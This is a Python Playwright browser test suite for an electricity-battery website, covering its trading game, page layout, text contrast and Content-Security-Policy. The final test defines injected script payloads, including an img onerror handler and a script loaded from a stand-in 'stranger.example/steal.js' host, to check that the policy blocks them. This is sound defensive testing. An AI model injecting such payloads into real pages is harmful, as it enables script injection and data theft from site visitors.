"""T-369 to T-372 and T-386: the public site in a real browser (D-103, D-105), at the size of a
computer and of a phone, with the made-up state of `site_samples` (never real data, T-14).

The browser is the Chrome of the machine: the one of GitHub's runners, or the Chromium that
`BROWSER_PATH` names. Nothing is downloaded, and no page may ask another site for anything.
"""

import functools
import http.server
import json
import os
import re
import shutil
import threading
from collections.abc import Iterator
from contextlib import contextmanager
from datetime import date
from pathlib import Path
from typing import Any

import pytest
from playwright.sync_api import Browser, Page, Request, Route, expect, sync_playwright

from electricity_battery.battery.model import Battery
from electricity_battery.live.state import LiveStore
from electricity_battery.public import build, content, test_year
from tests.unit import site_samples as ss

pytestmark = pytest.mark.browser
COMPUTER = {"width": 1280, "height": 900}
PHONE = {"width": 390, "height": 844}
FIRST = date(2026, 12, 21)
LAYOUT = ss.Layout(first=FIRST, days=14, evaluated=13, safety={date(2026, 12, 23)})
CHROMES = ("google-chrome", "chromium", "chromium-browser")


def chrome() -> str:
    named = [os.environ.get("BROWSER_PATH"), "/opt/pw-browsers/chromium"]
    found = [p for p in named if p and Path(p).exists()] + [
        p for name in CHROMES if (p := shutil.which(name))
    ]
    assert found, "these tests need Chrome or Chromium: set BROWSER_PATH to it"
    return found[0]


class _Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format: str, *args: Any) -> None:
        pass


@pytest.fixture(scope="module")
def folder(tmp_path_factory: pytest.TempPathFactory) -> Path:
    data = tmp_path_factory.mktemp("web")
    prices = ss.make_state(data / "data", LAYOUT)
    site = content.collect(LiveStore(data / "data"), prices, test_year.load())
    build.write_site(site, data / "site")
    return data / "site"


@pytest.fixture(scope="module")
def address(folder: Path) -> Iterator[str]:
    handler = functools.partial(_Quiet, directory=str(folder))
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield f"http://127.0.0.1:{server.server_address[1]}"
    server.shutdown()
    server.server_close()
    thread.join()


@pytest.fixture(scope="module")
def browser() -> Iterator[Browser]:
    with sync_playwright() as playwright:
        found = playwright.chromium.launch(executable_path=chrome(), args=["--no-sandbox"])
        yield found
        found.close()


@contextmanager
def opened(browser: Browser, address: str, size: dict[str, int], **more: Any) -> Iterator[Page]:
    """A page that fails the test if it breaks or asks another site for anything."""
    context = browser.new_context(
        viewport={"width": size["width"], "height": size["height"]},
        has_touch=size is PHONE, reduced_motion="reduce", **more,
    )  # fmt: skip
    page = context.new_page()
    wrong: list[str] = []

    def asked(request: Request) -> None:
        if not request.url.startswith(address):
            wrong.append(f"asks {request.url}")

    page.on("request", asked)
    page.on("pageerror", lambda error: wrong.append(str(error)))
    page.on("console", lambda m: wrong.append(m.text) if m.type in ("error", "warning") else None)
    yield page
    context.close()
    assert wrong == []


def day_api(folder: Path, day: str) -> dict[str, Any]:
    found: dict[str, Any] = json.loads((folder / "api" / "v1" / "days" / f"{day}.json").read_text())
    return found


def euros_in(text: str | None) -> float:
    return float((text or "").replace(" €", "").replace(",", "").replace("\u2212", "-"))


# ---------------------------------------------------------------- T-369

PAY = "([battery, orders, prices, power]) => Game.pay(battery, orders, prices, power)"


# T-369
def test_t369_the_game_pays_the_same_euros_as_the_system(
    folder: Path, address: str, browser: Browser
) -> None:
    with opened(browser, address, COMPUTER) as page:
        page.goto(f"{address}/beat-the-model.html")
        rules = json.loads(page.locator(".game").get_attribute("data-battery") or "")
        battery = Battery()
        assert rules == {
            "power": battery.power_mw, "energy": battery.energy_mwh,
            "roundTrip": battery.round_trip, "wear": battery.degradation_eur_per_mwh,
            "uses": battery.cycles_per_day,
        }  # fmt: skip
        days = json.loads(page.locator(".game").get_attribute("data-days") or "")
        assert len(days) == 12
        # The plan of the system, order by order: the forecast gives what it expected.
        for day in days:
            found = day_api(folder, day)
            periods = found["periods"]
            pairs = list(zip(periods["charge_mw"], periods["discharge_mw"], strict=True))
            orders = [1 if buys else 2 if sells else 0 for buys, sells in pairs]
            power = [buys or sells for buys, sells in pairs]
            paid = page.evaluate(PAY, [rules, orders, periods["forecast"], power])
            assert paid["euros"] == pytest.approx(found["planned_euros"], abs=0.05), day
            assert paid["level"] == pytest.approx(periods["stored_mwh"], abs=0.005)
            # And at the real prices, the same sum done here apart.
            real = page.evaluate(PAY, [rules, orders, periods["price"], power])
            by_hand = sum(
                price * (sells - buys) / 4 - battery.degradation_eur_per_mwh * sells / 4
                for price, (buys, sells) in zip(periods["price"], pairs, strict=True)
            )
            assert real["euros"] == pytest.approx(by_hand, abs=0.05), day

        def played(plan: list[int], prices: list[float]) -> dict[str, Any]:
            orders = [order for order in plan for _ in range(4)]
            result: dict[str, Any] = page.evaluate(PAY, [rules, orders, prices, None])
            return result

        flat = [50.0] * 96
        # Full, it does not buy; empty, it does not sell; nothing done is nothing paid.
        full = played([1] * 24, flat)
        assert max(full["level"]) == pytest.approx(battery.energy_mwh)
        assert full["why"][-1] == "full"
        assert full["euros"] == pytest.approx(-50 * battery.energy_mwh / battery.round_trip**0.5)
        assert played([2] * 24, flat)["euros"] == 0
        assert played([2] * 24, flat)["why"][0] == "empty"
        assert played([0] * 24, flat)["euros"] == 0
        # Two uses a day: the third time it rests.
        third = played([1, 1, 1, 2, 2] * 3 + [0] * 9, [100.0] * 96)
        sold = sum(m for m, o in zip(third["moved"], [1, 1, 1, 2, 2] * 3 * 4, strict=False) if o)
        assert sold > 0
        assert "rest" in third["why"][52:60]
        # One use, by hand: buys at 10 and sells at 100 (the example of How it works).
        one = played([1] * 3 + [0] * 9 + [2] * 3 + [0] * 9, [10.0] * 48 + [100.0] * 48)
        assert one["euros"] == pytest.approx(138.15, abs=0.01)
        # The example it offers is a plan that earns something with the forecast.
        forecast = day_api(folder, days[0])["periods"]["forecast"]
        example = page.evaluate("f => Game.simplePlan(f)", forecast)
        assert (example.count(1), example.count(2)) == (3, 2)
        assert example.index(1) < example.index(2)
        assert played(example, forecast)["euros"] > 0


# ---------------------------------------------------------------- T-370


# T-370
def test_t370_the_real_price_waits_for_the_switch_and_only_the_first_try_counts(
    folder: Path, address: str, browser: Browser
) -> None:
    with opened(browser, address, COMPUTER) as page:
        page.goto(f"{address}/beat-the-model.html")
        page.wait_for_selector(".board .chart")
        day = page.locator(".chip[aria-pressed=true]").get_attribute("data-day") or ""
        assert day == "2027-01-02"  # the last one paid
        found = day_api(folder, day)
        assert page.locator(".real").count() == 0
        assert "Still in the dark" in page.locator(".result").inner_text()
        assert f"{found['euros']['used']:.2f}" not in page.locator("main").inner_text()
        expected = page.locator(".expected strong").nth(1).text_content()
        assert euros_in(expected) == pytest.approx(found["planned_euros"], abs=0.005)
        # A first try with nothing in it: the system wins. The plan is then closed.
        page.click(".switch")
        assert page.locator(".result .real").count() == 1
        money = page.locator(".money strong").all_text_contents()
        assert [euros_in(m) for m in money] == [0.0, found["euros"]["used"], found["max_euros"]]
        assert page.locator(".score b").all_text_contents() == ["0", "1"]
        assert page.locator(".hour").first.is_disabled()
        # Again, now knowing the prices: it is paid, and the score does not move.
        page.click("text=Try this day again")
        assert page.locator(".real").count() == 0
        page.click("text=Show me an example")
        page.click(".switch")
        assert euros_in(page.locator(".money strong").first.text_content()) != 0
        assert page.locator(".score b").all_text_contents() == ["0", "1"]
        assert "1 day played" in page.locator(".score").inner_text()


# ---------------------------------------------------------------- T-371


# T-371
@pytest.mark.parametrize("size", [COMPUTER, PHONE], ids=["computer", "phone"])
def test_t371_every_page_opens_and_fits(
    folder: Path, address: str, browser: Browser, size: dict[str, int]
) -> None:
    safety = "days/2026-12-23.html"
    with opened(browser, address, size) as page:
        for name in (*dict(build.MENU), "days/2026-12-29.html", safety, "days/2027-01-03.html"):
            page.goto(f"{address}/{name}", wait_until="networkidle")
            assert page.evaluate("document.fonts.ready.then(f => f.status)") == "loaded"
            for family in ("Fraunces", "Inter"):
                assert page.evaluate(f"document.fonts.check('700 20px {family}')"), name
            wide = page.evaluate("document.documentElement.scrollWidth")
            assert wide <= size["width"], name
            # No word of a page ends outside it either.
            outside = page.evaluate(
                """() => [...document.querySelectorAll("h1,h2,h3,p,a,button,strong,td,th,li")]
                .filter(e => e.offsetParent && !e.closest(".values,.vh")
                  && e.getBoundingClientRect().right > innerWidth + 1).map(e => e.textContent)"""
            )
            assert outside == [], name
        # The page of LinkedIn's link says who it belongs to, and every menu link works.
        page.goto(f"{address}/")
        for link in dict(build.MENU):
            page.click(f'nav a[href$="{link}"]')
            assert page.url.endswith(link)
            assert page.locator("nav a[aria-current=page]").get_attribute("href") == link


# T-371
def test_t371_the_diary_opens_days_and_changes_month(
    folder: Path, address: str, browser: Browser
) -> None:
    for size in (COMPUTER, PHONE):
        with opened(browser, address, size) as page:
            page.goto(f"{address}/day-by-day.html")
            shown = page.locator(".month:visible h3")
            assert shown.all_text_contents() == ["January 2027"]
            press = page.tap if size is PHONE else page.click
            press('.month:visible a.arrow[href="#m-2026-12"]')
            assert shown.all_text_contents() == ["December 2026"]
            press('.days a[href="days/2026-12-29.html"]')
            expect(page.locator(".day h3")).to_have_text("Tuesday 29 December")
            assert page.url.endswith("day-by-day.html")
            assert "Who won on 29 December?" in page.locator(".winners").inner_text()
            assert page.locator("[aria-current=true]").count() == 1
            # The value of each quarter-hour, with the pointer and with the keys.
            chart = page.locator(".day svg.chart")
            chart.focus()
            page.keyboard.press("ArrowRight")
            page.keyboard.press("ArrowRight")
            periods = day_api(folder, "2026-12-29")["periods"]
            said = page.locator(".tip").inner_text()
            assert said.startswith("00:15")
            assert f"real price: {periods['price'][1]:.2f} €/MWh" in said
            page.keyboard.press("Escape")
            assert page.locator(".tip").count() == 0
            box = chart.bounding_box()
            assert box
            page.mouse.move(box["x"] + box["width"] * 40.5 / 96, box["y"] + box["height"] / 2)
            assert page.locator(".tip").inner_text().startswith("10:00")
            # The keyboard opens a day too, and one that cannot be read opens its page.
            page.locator('.days a[href="days/2026-12-28.html"]').press("Enter")
            expect(page.locator(".day h3")).to_have_text("Monday 28 December")
    # Without JavaScript every month is there and a battery is a link to its page.
    with opened(browser, address, PHONE, java_script_enabled=False) as page:
        page.goto(f"{address}/day-by-day.html")
        assert page.locator(".month:visible").count() == 2
        page.tap('.days a[href="days/2026-12-29.html"]')
        page.wait_for_url("**/days/2026-12-29.html")
        assert page.locator("h1").inner_text() == "Tuesday 29 December"


# T-371
def test_t371_a_game_with_the_mouse_with_the_finger_and_with_the_keyboard(
    address: str, browser: Browser
) -> None:
    ends = []
    for how, size in (("mouse", COMPUTER), ("finger", PHONE), ("keyboard", COMPUTER)):
        with opened(browser, address, size) as page:
            page.goto(f"{address}/beat-the-model.html")
            page.wait_for_selector(".board .chart")
            hint = page.locator(".tools .hand")

            def press(what: str, how: str = how, page: Page = page) -> None:
                target = page.locator(what)
                if how == "keyboard":
                    target.press("Enter")
                elif how == "finger":
                    target.tap()
                else:
                    target.click()

            def choose(hours: range, how: str = how, page: Page = page) -> None:
                """The mouse drags over the hours; the others press them one by one."""
                cells = [page.locator(f'[data-hour="{h}"]') for h in hours]
                if how != "mouse":
                    for h in hours:
                        press(f'[data-hour="{h}"]')
                    return
                cells[0].scroll_into_view_if_needed()
                boxes = [cell.bounding_box() for cell in cells]
                for k, box in enumerate(boxes):
                    assert box
                    page.mouse.move(box["x"] + box["width"] / 2, box["y"] + 20, steps=4)
                    if k == 0:
                        page.mouse.down()
                page.mouse.up()

            assert hint.inner_text() == "now click the cheap hours"
            press('.chip[data-day="2027-01-01"]')
            page.wait_for_selector('.chip[data-day="2027-01-01"][aria-pressed=true]')
            choose(range(6, 9))
            assert page.locator(".hour.buy").count() == 3
            assert hint.inner_text() == "now press Sell for the dear hours"
            press("[data-tool='2']")
            assert hint.inner_text() == "now click dear hours that come later"
            choose(range(18, 20))
            assert page.locator(".hour.sell").count() == 2
            assert hint.inner_text() == "ready? turn on the switch below"
            if how == "keyboard":  # the focus stays where the player is
                assert page.evaluate("document.activeElement.dataset.hour") == "19"
            press(".switch")
            assert page.locator(".result h2").count() == 1
            ends.append(page.locator(".money strong").all_text_contents())
            assert "days won" in page.locator(".score").inner_text() or "played" in (
                page.locator(".score").inner_text()
            )
            # The other month has its own days, and the next day to play is another one.
            press('[data-month="2026-12"]')
            assert page.locator(".chip").count() == 10
            press(".switch")
            page.wait_for_selector(".dark-day")
            assert page.locator(".chip[aria-pressed=true]").get_attribute("data-day") == (
                "2026-12-31"
            )
    assert ends[0] == ends[1] == ends[2]


# ---------------------------------------------------------------- T-372

CONTRAST = r"""() => {
  const rgb = c => (c.match(/[\d.]+/g) || []).map(Number);
  const light = ([r, g, b]) => [r, g, b].map(v => v / 255)
    .map(v => v <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4)
    .reduce((sum, v, i) => sum + v * [.2126, .7152, .0722][i], 0);
  const low = [];
  for (const e of document.querySelectorAll("body *")) {
    if (e.closest("svg,.vh,noscript,[aria-hidden=true],:disabled")) continue;
    if (!e.getClientRects().length) continue;
    if (![...e.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())) continue;
    let behind = e;
    const clear = b => rgb(getComputedStyle(b).backgroundColor)[3] === 0;
    while (behind && clear(behind)) behind = behind.parentElement;
    const back = behind ? rgb(getComputedStyle(behind).backgroundColor) : [255, 255, 255];
    const style = getComputedStyle(e);
    const [a, b] = [light(rgb(style.color)), light(back)].sort((x, y) => y - x);
    const size = parseFloat(style.fontSize);
    const large = size >= 24 || (size >= 18.6 && Number(style.fontWeight) >= 700);
    const ratio = (a + .05) / (b + .05);
    const words = e.textContent.trim().slice(0, 40);
    if (ratio < (large ? 3 : 4.5)) low.push(`${words}: ${ratio.toFixed(2)}`);
  }
  return low;
}"""


# T-372
def test_t372_every_word_can_be_read_on_what_is_behind_it(address: str, browser: Browser) -> None:
    for size in (COMPUTER, PHONE):
        with opened(browser, address, size) as page:
            for name in (*dict(build.MENU), "days/2026-12-29.html"):
                page.goto(f"{address}/{name}", wait_until="networkidle")
                assert page.evaluate(CONTRAST) == [], (name, size)
            page.goto(f"{address}/beat-the-model.html")
            page.click("text=Show me an example")
            page.click(".switch")
            assert page.evaluate(CONTRAST) == []
            # The rule can fail.
            page.set_content('<body style="background:#fff"><p style="color:#ccc">faint</p>')
            found = page.evaluate(CONTRAST)
            assert len(found) == 1
            assert re.match(r"faint: 1\.\d", found[0])


# ---------------------------------------------------------------- T-386

STRANGER = "https://stranger.example"
# What someone would try to slip into a page: a script written in it, one that waits for a
# picture that fails, and one of another site.
SLIPPED = f"""<script>window.slipped = ["inside"];</script>
<img src="data:," onerror="(window.slipped ??= []).push('picture')">
<script src="{STRANGER}/steal.js"></script></body>"""
ASK = f"""() => fetch("{STRANGER}/visits").then(() => "sent", () => "refused")"""


# T-386
def test_t386_with_the_content_rule_the_site_works_the_same(
    folder: Path, address: str, browser: Browser
) -> None:
    """`opened` fails with any warning of the browser, and a block of the rule is one."""
    with opened(browser, address, COMPUTER) as page:
        for path in sorted(folder.rglob("*.html")):
            name = path.relative_to(folder).as_posix()
            page.goto(f"{address}/{name}", wait_until="networkidle")
            assert page.evaluate("document.fonts.ready.then(f => f.status)") == "loaded"
            assert page.locator("meta[http-equiv=Content-Security-Policy]").count() == 1, name
        page.goto(f"{address}/day-by-day.html")
        page.click('.month:visible .days a[href="days/2027-01-02.html"]')
        expect(page.locator(".day h3")).to_have_text("Saturday 2 January")
        page.goto(f"{address}/beat-the-model.html")
        page.click("text=Show me an example")
        page.click(".switch")
        assert page.locator(".result .real").count() == 1


# T-386
@pytest.mark.parametrize("name", ["index.html", "beat-the-model.html", "days/2026-12-29.html"])
def test_t386_a_slipped_script_does_not_run_and_nothing_is_told_to_a_stranger(
    folder: Path, address: str, browser: Browser, name: str
) -> None:
    good = (folder / name).read_text()
    rule = re.search(r'<meta http-equiv="Content-Security-Policy"[^>]*>', good)
    assert rule
    attacked = good.replace("</body>", SLIPPED)
    assert attacked != good

    def visit(html: str) -> tuple[list[str], str, list[str]]:
        page = browser.new_page()
        told: list[str] = []

        def stranger(route: Route) -> None:
            told.append(route.request.url.removeprefix(STRANGER))
            route.fulfill(
                body="(window.slipped ??= []).push('stranger')",
                content_type="text/javascript",
                headers={"Access-Control-Allow-Origin": "*"},
            )

        page.route(f"{STRANGER}/**", stranger)
        page.route(f"{address}/{name}", lambda route: route.fulfill(body=html))
        page.goto(f"{address}/{name}", wait_until="networkidle")
        ran = sorted(page.evaluate("window.slipped ?? []"))
        answer: str = page.evaluate(ASK)
        page.close()
        return ran, answer, told

    assert visit(attacked) == ([], "refused", [])
    # Without the rule all of it works, so the test sees what it has to see.
    ran, answer, told = visit(attacked.replace(rule[0], ""))
    assert ran == ["inside", "picture", "stranger"]
    assert answer == "sent"
    assert told == ["/steal.js", "/visits"]
